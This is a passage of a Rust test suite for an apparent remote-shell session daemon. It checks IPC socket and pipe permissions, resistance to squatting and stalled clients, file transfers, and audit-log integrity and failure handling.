    let socket = || rustix::net::socket(AddressFamily::UNIX, SocketType::STREAM, None).unwrap();
    let listener = socket();
    rustix::net::bind(&listener, &address).unwrap();
    rustix::net::listen(&listener, 1).unwrap();
    let mut waiting = Vec::new();
    let full = (0..64).any(|_| {
        let one_more = socket();
        rustix::io::ioctl_fionbio(&one_more, true).unwrap();
        let taken = rustix::net::connect(&one_more, &address).is_ok();
        waiting.push(one_more);
        !taken
    });
    assert!(full, "the socket lets any number wait");

    let (tell, told) = std::sync::mpsc::channel();
    let listing = sockets.clone();
    // A thread that is never joined: the test is to fail, not to wait with it.
    std::thread::spawn(move || {
        let _ = tell.send((listing.list_sessions(), listing.resolve(None)));
    });
    let (listed, resolved) =
        tokio::task::spawn_blocking(move || told.recv_timeout(Duration::from_secs(10)))
            .await
            .unwrap()
            .expect("the listing ends");
    // Linux says that no more can wait, which shows that something listens. Other
    // systems refuse, as they do where nothing listens: the socket is not listed.
    if cfg!(target_os = "linux") {
        assert_eq!(listed.unwrap(), ["one"]);
        assert_eq!(resolved.unwrap(), "one");
    }
    // And asking it ends, with no answer.
    let asked = timeout(PATIENCE, sockets.request("one", Request::Status))
        .await
        .expect("the request ends");
    assert!(asked.is_err(), "nothing took the connection");
    // Nor is its name given to another session process.
    if cfg!(target_os = "linux") {
        let rig = Rig::new().await;
        let (result, daemon) = rig.start(&sockets, "one").await;
        assert!(
            matches!(result, Err(DaemonError::Ipc(IpcError::NameInUse))),
            "{result:?}"
        );
        ended(daemon).await;
    }
    drop((listener, waiting));
}

/// A listener that does not hold the lock of the name is left alone too.
#[cfg(unix)]
#[tokio::test]
async fn a_socket_that_answers_is_never_removed() {
    use std::os::unix::fs::DirBuilderExt;

    let rig = Rig::new().await;
    let sockets = rig.sockets();
    let dir = rig.dir.path().join("run");
    std::fs::DirBuilder::new().mode(0o700).create(&dir).unwrap();
    let _listener = std::os::unix::net::UnixListener::bind(dir.join("one")).unwrap();
    let (result, daemon) = rig.start(&sockets, "one").await;
    assert!(matches!(result, Err(DaemonError::Ipc(IpcError::NameInUse))));
    ended(daemon).await;
    assert!(dir.join("one").exists());
}

#[tokio::test]
async fn socket_is_gone_after_session_ends() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    rig.handle.disconnect().await;
    ended(daemon).await;
    #[cfg(unix)]
    assert!(!rig.dir.path().join("run/one").exists());
    none_listed(&sockets).await;
    assert!(matches!(
        sockets.request("one", Request::Status).await.map(drop),
        Err(IpcError::NoSession)
    ));
}

#[cfg(unix)]
#[tokio::test]
async fn socket_and_dir_are_owner_only() {
    use std::os::unix::fs::PermissionsExt;
    use std::path::PathBuf;

    let mode = |path: &PathBuf| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let dir = rig.dir.path().join("run");
    assert_eq!(mode(&dir), 0o700);
    assert_eq!(mode(&dir.join("one")), 0o600);
    assert_eq!(mode(&dir.join("one.lock")), 0o600);
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

#[cfg(unix)]
#[tokio::test]
async fn a_directory_that_others_can_reach_is_refused() {
    use std::os::unix::fs::{PermissionsExt, symlink};

    let rig = Rig::new().await;
    let dir = rig.dir.path().join("run");
    std::fs::create_dir(&dir).unwrap();
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o750)).unwrap();
    let link = rig.dir.path().join("link");
    let private = rig.dir.path().join("private");
    std::fs::create_dir(&private).unwrap();
    std::fs::set_permissions(&private, std::fs::Permissions::from_mode(0o700)).unwrap();
    symlink(&private, &link).unwrap();

    for path in [dir, link] {
        let sockets = LocalSockets::at(&path);
        assert!(matches!(
            sockets.request("one", Request::Status).await.map(drop),
            Err(IpcError::UnsafeDirectory)
        ));
        assert!(matches!(
            sockets.list_sessions(),
            Err(IpcError::UnsafeDirectory)
        ));
        let (result, daemon) = rig.start(&sockets, "one").await;
        assert!(matches!(
            result,
            Err(DaemonError::Ipc(IpcError::UnsafeDirectory))
        ));
        ended(daemon).await;
    }
}

/// Who may open the pipe, as Windows itself reports it.
#[cfg(windows)]
#[tokio::test]
async fn the_pipe_admits_the_current_user_only() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let pipe = sockets.endpoint_name("one").unwrap();
    let script = format!(
        "$p = New-Object System.IO.Pipes.NamedPipeClientStream('.', '{pipe}', 'InOut'); \
         $p.Connect(10000); \
         $sid = [System.Security.Principal.SecurityIdentifier]; \
         $p.GetAccessControl().GetAccessRules($true, $true, $sid) | \
         ForEach-Object {{ \"$($_.AccessControlType) $($_.IdentityReference.Value)\" }}; \
         \"Me $([System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value)\""
    );
    let output = tokio::process::Command::new("powershell")
        .args(["-NoProfile", "-NonInteractive", "-Command", &script])
        .output()
        .await
        .unwrap();
    let text = String::from_utf8_lossy(&output.stdout);
    let lines: Vec<&str> = text.lines().collect();
    let me = lines
        .last()
        .and_then(|line| line.strip_prefix("Me "))
        .unwrap_or_else(|| panic!("{output:?}"));
    assert_eq!(
        lines[..lines.len() - 1],
        [format!("Allow {me}")],
        "{output:?}"
    );
    assert!(pipe.starts_with(&format!("reachshell-{me}")), "{pipe}");
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// Somebody else who created the pipe first keeps the session process out.
#[cfg(windows)]
#[tokio::test]
async fn a_pipe_that_exists_already_is_not_joined() {
    let rig = Rig::new().await;
    let sockets = rig.sockets();
    let pipe = sockets.endpoint_name("one").unwrap();
    let _squatter = tokio::net::windows::named_pipe::ServerOptions::new()
        .create(format!(r"\\.\pipe\{pipe}"))
        .unwrap();
    let (result, daemon) = rig.start(&sockets, "one").await;
    assert!(matches!(result, Err(DaemonError::Ipc(IpcError::NameInUse))));
    ended(daemon).await;
}

#[tokio::test]
async fn client_disconnecting_mid_exec_does_not_kill_the_session() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let mut replies = sockets.request("one", exec(slow())).await.unwrap();
    let first = timeout(PATIENCE, replies.next()).await.unwrap();
    assert!(matches!(first, Some(Ok(Reply::Out { .. }))), "{first:?}");
    drop(replies);

    // The command runs to its end and is recorded with its own result.
    rig.command_finished().await;
    let (stdout, _, _) = run(&sockets, "one", hello()).await;
    assert_eq!(stdout, b"out");
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
    let exits = rig.helper_exits();
    assert!(exits[0].contains(r#""exit":{"code":0}"#), "{exits:?}");
}

#[tokio::test]
async fn a_client_that_does_not_read_does_not_hold_the_session_up() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets().stall_limit(Duration::from_millis(500));
    let daemon = rig.active_on(&sockets, "one").await;

    // Connected, asked, and never read.
    let mut stuck = sockets.request("one", exec(flood())).await.unwrap();
    rig.command_finished().await;
    let (stdout, _, _) = run(&sockets, "one", hello()).await;
    assert_eq!(stdout, b"out");

    // What it reads now ends without a result.
    lost_without_a_result(&mut stuck).await;
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// One client that is given up must not keep another one waiting.
#[tokio::test]
async fn two_clients_that_do_not_read_are_both_dropped() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets().stall_limit(Duration::from_millis(500));
    let daemon = rig.active_on(&sockets, "one").await;
    // One after the other, so that the first is given up first: its command
    // only finishes once its output is no longer wanted.
    let mut first = sockets.request("one", exec(flood())).await.unwrap();
    rig.command_finished().await;
    let mut second = sockets.request("one", exec(flood())).await.unwrap();
    rig.command_finished().await;

    // The second one reads again while the first still takes nothing.
    lost_without_a_result(&mut second).await;
    lost_without_a_result(&mut first).await;
    let (stdout, _, _) = run(&sockets, "one", hello()).await;
    assert_eq!(stdout, b"out");
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

#[tokio::test]
async fn disconnect_ends_a_running_command_and_tells_its_client() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let mut replies = sockets.request("one", exec(slow())).await.unwrap();
    timeout(PATIENCE, replies.next()).await.unwrap();
    assert_eq!(
        all(&sockets, "one", Request::Disconnect).await,
        vec![Reply::Done]
    );
    let last = timeout(PATIENCE, async {
        loop {
            match replies.next().await {
                Some(Ok(Reply::Out { .. })) => {}
                other => break other,
            }
        }
    })
    .await
    .unwrap();
    assert!(
        matches!(
            last,
            Some(Ok(Reply::Error {
                kind: ErrorKind::Lost,
                ..
            }))
        ),
        "{last:?}"
    );
    ended(daemon).await;
    assert_eq!(rig.helper_exits().len(), 1);
}

#[tokio::test]
async fn clients_that_leave_at_once_do_not_stop_the_others() {
    let rig = Rig::new().await;
    let sockets = rig.sockets();
    let (result, daemon) = rig.start(&sockets, "one").await;
    result.unwrap();
    for _ in 0..200 {
        // On Windows a busy pipe may refuse one; that is as good.
        drop(sockets.connect_raw("one").await);
    }
    assert_eq!(all(&sockets, "one", Request::Status).await.len(), 1);
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

#[tokio::test]
async fn silent_clients_do_not_keep_the_others_out() {
    let rig = Rig::new().await;
    let sockets = rig.sockets().request_timeout(Duration::from_millis(500));
    let (result, daemon) = rig.start(&sockets, "one").await;
    result.unwrap();
    let mut silent = Vec::new();
    for _ in 0..MAX_IPC_CONNECTIONS {
        silent.push(sockets.connect_raw("one").await.unwrap());
    }
    assert_eq!(
        all(&sockets, "one", Request::Disconnect).await,
        vec![Reply::Done]
    );
    ended(daemon).await;
}

/// A pipe that others hold every instance of keeps a client waiting before it
/// has sent anything. A socket on Unix lets it connect and wait there.
#[cfg(windows)]
#[tokio::test]
async fn a_request_that_finds_every_place_taken_was_not_sent() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let mut silent = Vec::new();
    // They have 10 seconds to say something before they lose their places.
    let full = loop {
        let one_more = timeout(Duration::from_secs(1), sockets.connect_raw("one")).await;
        match one_more {
            Ok(connection) => silent.push(connection.unwrap()),
            Err(_) => break silent.len(),
        }
    };
    assert!(full >= MAX_IPC_CONNECTIONS, "{full}");
    let hurried = rig.sockets().request_timeout(Duration::from_secs(1));
    let Err(error) = hurried.request("one", Request::Disconnect).await else {
        panic!("there was a place");
    };
    assert!(matches!(error, IpcError::Unreached), "{error:?}");
    drop(silent);
    // It was not carried out: the session is still there to be ended.
    assert_eq!(
        all(&sockets, "one", Request::Disconnect).await,
        vec![Reply::Done]
    );
    ended(daemon).await;
}

#[tokio::test]
async fn files_and_information_go_through_the_session_process() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let at = |name: &str| rig.dir.path().join(name);
    let named = |name: &str| at(name).to_str().unwrap().to_owned();
    std::fs::write(at("source"), b"new").unwrap();
    let transferred = |replaced| {
        vec![Reply::Transferred {
            size: 3,
            sha256: "11507a0e2f5e69d5dfa40a62a1bd7b6ee57e6bcd85c67c9b8431b36fff21c437".to_owned(),
            replaced,
        }]
    };
    let failed = |local, reason| vec![Reply::Failed { local, reason }];
    let target = named("target");
    for (request, expected) in [
        (push(&at("source"), &target, false), transferred(false)),
        (
            push(&at("source"), &target, false),
            failed(false, Failure::Exists),
        ),
        (push(&at("source"), &target, true), transferred(true)),
        (pull(&target, &at("back"), false), transferred(false)),
        (
            pull(&target, &at("back"), false),
            failed(true, Failure::Exists),
        ),
        (pull(&target, &at("back"), true), transferred(true)),
        (
            push(&at("none"), &target, true),
            failed(true, Failure::NotFound),
        ),
    ] {
        assert_eq!(all(&sockets, "one", request.clone()).await, expected);
    }
    assert_eq!(std::fs::read(at("back")).unwrap(), b"new");
    match all(&sockets, "one", Request::Info).await.as_slice() {
        [Reply::Info { info }] => assert_eq!(info.os, std::env::consts::OS),
        other => panic!("{other:?}"),
    }
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// The session process is in another directory than whoever asks.
#[tokio::test]
async fn a_relative_local_path_is_a_bad_request() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let absolute = rig.dir.path().join("file");
    let long = "a".repeat(MAX_TRANSFER_PATH_LEN + 1);
    let mut wrong = vec![
        (PathBuf::from("Cargo.toml"), "remote"),
        (PathBuf::new(), "remote"),
        // The path on the host is looked at here too.
        (absolute.clone(), ""),
        (absolute.clone(), "a\0"),
        (absolute, long.as_str()),
    ];
    if cfg!(windows) {
        wrong.push((PathBuf::from("C:file"), "remote"));
        wrong.push((PathBuf::from("\\file"), "remote"));
    }
    for (local, remote) in wrong {
        for request in [push(&local, remote, true), pull(remote, &local, true)] {
            let replies = all(&sockets, "one", request).await;
            assert_eq!(error_kind(&replies), ErrorKind::BadRequest, "{local:?}");
        }
    }
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
    // Nothing reached the host.
    let event = next(&mut rig.events).await;
    assert!(matches!(event, HostEvent::SessionEnded { .. }), "{event:?}");
}

#[tokio::test]
async fn without_an_active_session_nothing_is_transferred() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let local = rig.dir.path().join("file");
    for request in [
        push(&local, "remote", true),
        pull("remote", &local, true),
        Request::Info,
    ] {
        let replies = all(&sockets, "one", request).await;
        assert_eq!(error_kind(&replies), ErrorKind::NotActive);
    }
    assert!(!local.exists());
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

#[tokio::test]
async fn a_transfer_outlives_the_command_that_asked_for_it() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let source = rig.dir.path().join("source");
    let target = rig.dir.path().join("target");
    let size = 16 * 1024 * 1024;
    std::fs::write(&source, vec![7; size]).unwrap();
    let request = push(&source, target.to_str().unwrap(), false);
    let replies = sockets.request("one", request).await.unwrap();
    let event = next(&mut rig.events).await;
    assert!(
        matches!(event, HostEvent::TransferStarted { .. }),
        "{event:?}"
    );
    assert!(!target.exists(), "it is still on its way");
    drop(replies);
    match next(&mut rig.events).await {
        HostEvent::TransferFinished { size: moved, .. } => assert_eq!(moved, size as u64),
        other => panic!("{other:?}"),
    }
    assert_eq!(std::fs::metadata(&target).unwrap().len(), size as u64);
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// The one log that a session process has made here, as that has to name it.
fn its_log(rig: &Rig) -> (PathBuf, Reply) {
    its_log_when(rig, false)
}

fn its_log_when(rig: &Rig, closed: bool) -> (PathBuf, Reply) {
    let logs: Vec<_> = std::fs::read_dir(rig.dir.path().join("helper"))
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    let [path] = &logs[..] else {
        panic!("{logs:?}");
    };
    let log = std::fs::read_to_string(path).unwrap();
    let last = log.lines().last().unwrap();
    let named = Reply::Log {
        path: path.to_str().unwrap().to_owned(),
        records: u64::try_from(log.lines().count())
            .unwrap()
            .try_into()
            .unwrap(),
        last_line: HEXLOWER.encode(&Sha256::digest(last)),
        closed,
    };
    (path.clone(), named)
}

#[tokio::test]
async fn a_session_process_names_its_own_log_as_far_as_it_is_written() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (code, daemon) = rig.pending("one").await;
    assert_eq!(all(&sockets, "one", Request::Log).await, [Reply::NoLogYet]);
    rig.handle.decide(Decision::Code(code)).await;
    assert_eq!(all(&sockets, "one", Request::Wait).await, [Reply::Approved]);
    let (path, opened) = its_log(&rig);
    assert!(path.is_absolute());
    assert_eq!(
        all(&sockets, "one", Request::Log).await,
        std::slice::from_ref(&opened)
    );
    run(&sockets, "one", hello()).await;
    let (_, later) = its_log(&rig);
    assert_ne!(later, opened);
    assert_eq!(all(&sockets, "one", Request::Log).await, [later]);
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// What it says of its log is what it wrote, not what stands there now. On Windows nobody
/// else can write the log.
#[cfg(unix)]
#[tokio::test]
async fn a_log_that_was_altered_or_replaced_is_named_as_it_was_written() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let (path, named) = its_log(&rig);
    let log = std::fs::read_to_string(&path).unwrap();
    std::fs::write(&path, log.replace(LABEL, "anna@lapdog")).unwrap();
    assert_ne!(its_log(&rig).1, named);
    assert_eq!(
        all(&sockets, "one", Request::Log).await,
        std::slice::from_ref(&named)
    );
    std::fs::remove_file(&path).unwrap();
    assert_eq!(all(&sockets, "one", Request::Log).await, [named]);
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// Whoever watched the log gets its last records too, whoever ended the session: the
/// process stays until they have asked once more, and no longer.
#[tokio::test]
async fn a_log_that_was_asked_for_is_named_once_more_after_its_last_record() {
    for by_host in [true, false] {
        let mut rig = Rig::new().await;
        let sockets = rig.sockets();
        let daemon = rig.active("one").await;
        all(&sockets, "one", Request::Log).await;
        run(&sockets, "one", hello()).await;
        let ends = sockets.clone();
        let since = std::time::Instant::now();
        let ending = tokio::spawn(async move {
            if !by_host {
                let done = all(&ends, "one", Request::Disconnect).await;
                assert_eq!(done, [Reply::Done]);
            }
        });
        if by_host {
            rig.handle.disconnect().await;
        }
        // Until it says so, the session process is asked as an app asks it.
        let last = loop {
            let replies = all(&sockets, "one", Request::Log).await;
            let [reply @ Reply::Log { closed, .. }] = &replies[..] else {
                panic!("{replies:?}");
            };
            if *closed {
                break reply.clone();
            }
        };
        ending.await.unwrap();
        ended(daemon).await;
        // It was told, so nobody was waited for. The goodbye has its own time.
        assert!(since.elapsed() < Duration::from_secs(3), "{by_host}");
        let (path, named) = its_log_when(&rig, true);
        assert_eq!(last, named, "{by_host}");
        let log = std::fs::read_to_string(path).unwrap();
        assert!(log.lines().last().unwrap().contains("session_closed"));
    }
}

/// Who watched and is gone costs the process three seconds, and nobody else anything.
#[tokio::test]
async fn a_session_process_stays_three_seconds_for_who_watched_and_else_not_at_all() {
    for watched in [false, true] {
        let mut rig = Rig::new().await;
        let sockets = rig.sockets();
        let daemon = rig.active("one").await;
        if watched {
            all(&sockets, "one", Request::Log).await;
        }
        let since = std::time::Instant::now();
        let done = all(&sockets, "one", Request::Disconnect).await;
        assert_eq!(done, [Reply::Done]);
        ended(daemon).await;
        assert_eq!(since.elapsed() >= Duration::from_secs(3), watched);
    }
}

/// After the end a command is refused as ever, also while the process stays for who
/// watched the log.
#[tokio::test]
async fn while_it_waits_to_name_its_log_a_session_process_does_nothing_more() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    all(&sockets, "one", Request::Log).await;
    rig.handle.disconnect().await;
    while !matches!(
        all(&sockets, "one", Request::Status).await[..],
        [Reply::Status {
            state: State::Ended,
            ..
        }]
    ) {}
    let replies = all(&sockets, "one", exec("echo hi")).await;
    assert_eq!(error_kind(&replies), ErrorKind::NotActive);
    let replies = all(&sockets, "one", Request::Wait).await;
    assert_eq!(error_kind(&replies), ErrorKind::NotActive);
    assert!(!daemon.is_finished());
    ended(daemon).await;
}

/// On Unix, where a connection can be made before the end and used after it. Nobody has
/// asked for the log before.
#[cfg(unix)]
#[tokio::test]
async fn a_session_that_is_over_names_no_log() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let late = sockets.connect_raw("one").await.unwrap();
    // Whoever connects next is accepted after it.
    all(&sockets, "one", Request::Status).await;
    all(&sockets, "one", Request::Disconnect).await;
    let reply = ask(late, &Request::Log).await;
    assert_eq!(error_kind(&[reply]), ErrorKind::NotActive);
    ended(daemon).await;
}

/// On Windows the log cannot be removed while it is open.
#[cfg(unix)]
#[tokio::test]
async fn an_audit_log_that_cannot_be_written_ends_the_session() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    // Connected while the session is there, and asking once it is over.
    let late = [
        sockets.connect_raw("one").await.unwrap(),
        sockets.connect_raw("one").await.unwrap(),
    ];
    // Whoever connects next is accepted after them.
    all(&sockets, "one", Request::Status).await;
    let logs = rig.dir.path().join("helper");
    for entry in std::fs::read_dir(logs).unwrap() {
        std::fs::remove_file(entry.unwrap().path()).unwrap();
    }
    let replies = all(&sockets, "one", exec("echo hi")).await;
    let Reply::Error { kind, message } = &replies[0] else {
        panic!("{replies:?}");
    };
    assert_eq!(*kind, ErrorKind::Lost);
    assert!(message.contains("audit log"), "{message}");
    // The host sees the session close, and no command.
    let event = next(&mut rig.events).await;
    assert!(matches!(event, HostEvent::SessionEnded { .. }), "{event:?}");
    // The command was never sent: it is not one whose outcome is unknown.
    let requests = [Request::Wait, exec("echo hi")];
    let kinds = [ErrorKind::Lost, ErrorKind::NotActive];
    for ((connection, request), kind) in late.into_iter().zip(requests).zip(kinds) {
        assert_eq!(
            ask(connection, &request).await,
            Reply::Error {
                kind,
                message: "the audit log could not be written".to_owned(),
            }
        );
    }
    ended(daemon).await;
    none_listed(&sockets).await;
    assert_note(
        &sockets,
        ErrorKind::Lost,
        "the audit log could not be written",
    );
}

/// The session is over from the moment its log fails, not only once the host has
/// taken the goodbye, which here it does not. On Windows the log cannot be
/// removed while it is open.
#[cfg(unix)]
#[tokio::test]
async fn a_session_without_its_log_is_over_before_the_host_hears_of_it() {
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
    use tokio::sync::watch;

    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    // Less than any packet fits in between, so nothing leaves the session process
    // that is not taken.
    let (near, helper_end) = tokio::io::duplex(16);
    let (host_end, far) = tokio::io::duplex(64 * 1024);
    let (mut from_helper, mut to_helper) = tokio::io::split(helper_end);
    let (mut from_host, mut to_host) = tokio::io::split(host_end);
    let (taking, mut is_taking) = watch::channel(true);
    tokio::spawn(async move { tokio::io::copy(&mut from_host, &mut to_helper).await });
    tokio::spawn(async move {
        let mut buffer = [0; 16];
        while let Ok(read @ 1..) = from_helper.read(&mut buffer).await {
            if is_taking.wait_for(|&taking| taking).await.is_err()
                || to_host.write_all(&buffer[..read]).await.is_err()
            {
                break;
            }
        }
    });
    let (code, daemon) = rig.start_over(&sockets, "one", near, far).await;
    rig.approve(&sockets, "one", code.expect("a code")).await;

    let go = rig.dir.path().join("go");
    let command = format!(
        "echo up; while [ ! -e '{}' ]; do sleep 0.05; done",
        go.display()
    );
    let mut replies = sockets.request("one", exec(&command)).await.unwrap();
    let up = timeout(PATIENCE, replies.next()).await.unwrap();
    assert!(matches!(up, Some(Ok(Reply::Out { .. }))), "{up:?}");
    for entry in std::fs::read_dir(rig.dir.path().join("helper")).unwrap() {
        std::fs::remove_file(entry.unwrap().path()).unwrap();
    }
    taking.send_replace(false);
    std::fs::write(&go, "").unwrap();
    // Its end cannot be recorded.
    let last = timeout(PATIENCE, replies.next()).await.unwrap();
    let Some(Ok(Reply::Error { message, .. })) = last else {
        panic!("{last:?}");
    };
    assert!(message.contains("audit log"), "{message}");

    assert_eq!(
        all(&sockets, "one", Request::Wait).await,
        vec![Reply::Error {
            kind: ErrorKind::Lost,
            message: "the audit log could not be written".to_owned(),
        }]
    );
    assert!(!daemon.is_finished(), "the goodbye is still on its way");
    taking.send_replace(true);
    ended(daemon).await;
}

/// The rest of a message that is refused by its length is taken, not left
/// unread: closing over that can throw the answer away.
#[tokio::test]
async fn a_client_that_says_too_much_is_told_so_after_its_last_word() {
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};

    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let mut connection = sockets.connect_raw("one").await.unwrap();
    let length = 4 * MAX_IPC_MESSAGE;
    let said = async {
        connection
            .write_all(&u32::try_from(length).unwrap().to_be_bytes())
            .await?;
        for _ in 0..length / 4096 {
            connection.write_all(&[b'x'; 4096]).await?;
        }
        Ok::<_, std::io::Error>(())
    };
    let said = timeout(PATIENCE, said).await.expect("all of it is taken");
    said.expect("all of it is taken");
    let mut answer = timeout(PATIENCE, connection.read_u32())
        .await
        .unwrap()
        .unwrap()
        .to_be_bytes()
        .to_vec();
    let body = u32::from_be_bytes(answer[..].try_into().unwrap());
    answer.resize(4 + usize::try_from(body).unwrap(), 0);
    connection.read_exact(&mut answer[4..]).await.unwrap();
    assert!(matches!(
        decode_reply(&answer),
        Ok(Reply::Error {
            kind: ErrorKind::BadRequest,
            ..
        })
    ));
    drop(connection);
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

#[tokio::test]
async fn disconnect_gets_through_when_every_other_place_is_taken() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let mut waiting = Vec::new();
    for _ in 0..MAX_IPC_CONNECTIONS {
        waiting.push(sockets.request("one", Request::Wait).await.unwrap());
    }
    let mut waiting = futures_util::stream::select_all(waiting);
    // One finds only the place that is not for it, and is told at once.
    let turned_away = timeout(PATIENCE, waiting.next()).await.expect("a reply");
    match turned_away.unwrap().unwrap() {
        Reply::Error { kind, message } => {
            assert_eq!(kind, ErrorKind::Busy);
            assert!(message.contains("too many requests"), "{message}");
        }
        other => panic!("{other:?}"),
    }
    let replies = all(&sockets, "one", Request::Disconnect).await;
    assert_eq!(replies, vec![Reply::Done]);
    drop(waiting);
    ended(daemon).await;
}

/// Every place for requests is taken, and clients that are told so neither read
/// that nor leave, more of them than are waited for. `disconnect` comes behind
/// them all.
#[tokio::test]
async fn clients_that_were_turned_away_do_not_hold_up_disconnect() {
    use tokio::io::AsyncWriteExt as _;

    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let mut waiting = Vec::new();
    for _ in 1..MAX_IPC_CONNECTIONS {
        waiting.push(sockets.request("one", Request::Wait).await.unwrap());
    }
    let status = encode(&Request::Status).unwrap();
    let (sent, mut all_sent) = mpsc::channel::<()>(1);
    let mut stuck = tokio::task::JoinSet::new();
    for _ in 0..2 * MAX_IPC_CONNECTIONS + 8 {
        let (sockets, status, sent) = (sockets.clone(), status.clone(), sent.clone());
        stuck.spawn(async move {
            let mut connection = sockets.connect_raw("one").await.unwrap();
            // One beyond what is waited for may be gone already.
            let _ = connection.write_all(&status).await;
            drop(sent);
            std::future::pending::<()>().await;
        });
    }
    drop(sent);
    // On Windows a client gets a pipe only once its turn has come.
    if cfg!(unix) {
        let _ = timeout(PATIENCE, all_sent.recv()).await.expect("all wait");
    }
    let since = std::time::Instant::now();
    let replies = all(&sockets, "one", Request::Disconnect).await;
    assert_eq!(replies, vec![Reply::Done]);
    let took = since.elapsed();
    assert!(took < Duration::from_secs(10), "it took {took:?}");
    drop((waiting, stuck));
    ended(daemon).await;
}

/// Why the session process has no answer about the host.
fn info_failure(replies: &[Reply]) -> (ErrorKind, &str) {
    let [Reply::Error { kind, message }] = replies else {
        panic!("{replies:?}");
    };
    (*kind, message)
}

/// `info` asks no command, so what it says of its failure speaks of none. Here
/// the host has no place left for it.
#[tokio::test]
async fn a_refused_question_about_the_host_is_not_worded_as_a_command() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;
    let mut running = Vec::new();
    // Each waits for a file that nobody makes, so that all hold their places,
    // however slowly the shells start, until the disconnect ends them. Their
    // timeout is the longest there is.
    let release = rig.dir.path().join("release").display().to_string();
    let holding = if cfg!(windows) {
        format!(
            "[Console]::Out.WriteLine('up'); \
             while (-not (Test-Path '{release}')) {{ Start-Sleep -Milliseconds 100 }}"
        )
    } else {
        format!("echo up; while [ ! -e '{release}' ]; do sleep 0.1; done")
    };
    for _ in 0..MAX_CONCURRENT_COMMANDS {
        let request = Request::Exec {
            shell: None,
            text: holding.clone(),
            timeout_secs: u32::try_from(MAX_COMMAND_TIMEOUT.as_secs()).unwrap(),
        };
        let mut replies = sockets.request("one", request).await.unwrap();
        let up = timeout(PATIENCE, replies.next()).await.unwrap();
        assert!(matches!(up, Some(Ok(Reply::Out { .. }))), "{up:?}");
        running.push(replies);
    }
    let replies = all(&sockets, "one", Request::Info).await;
    assert_eq!(
        info_failure(&replies),
        (ErrorKind::Refused, "the host did not take the question")
    );
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

// The note a session process leaves when it ends for another reason than
// `disconnect`.

/// The file of the note of `name`, in the directory of `LocalSockets::at(run)`.
fn note_file(run: &Path, name: &str) -> PathBuf {
    let directory = if cfg!(windows) {
        run.join("sessions")
    } else {
        run.to_owned()
    };
    directory.join(format!("{name}.ended"))
}

/// Writes `content` as the note of `name`, its owner's only.
fn plant(sockets: &LocalSockets, run: &Path, name: &str, content: &str) {
    // The directory, private as it has to be.
    sockets
        .leave_note(name, ErrorKind::Lost, "to be replaced")
        .unwrap();
    std::fs::write(note_file(run, name), content).unwrap();
}

/// The one note a session that ended this way leaves: the fixed line of the
/// reason and nothing else.
fn assert_note(sockets: &LocalSockets, kind: ErrorKind, message: &str) {
    assert_eq!(
        sockets.notes(),
        vec![("one".to_owned(), kind, message.to_owned())]
    );
}

#[tokio::test]
async fn a_refusal_leaves_a_note_that_is_taken_once() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    rig.handle.decide(Decision::Deny).await;
    ended(daemon).await;
    let refused = (
        ErrorKind::Refused,
        "the host did not approve the session".to_owned(),
    );
    assert_note(&sockets, refused.0, &refused.1);
    assert_eq!(sockets.take_note("one"), Some(refused));
    assert_eq!(sockets.take_note("one"), None);
    assert!(sockets.notes().is_empty());
}

#[tokio::test]
async fn a_session_the_host_ended_leaves_a_note_that_says_so() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
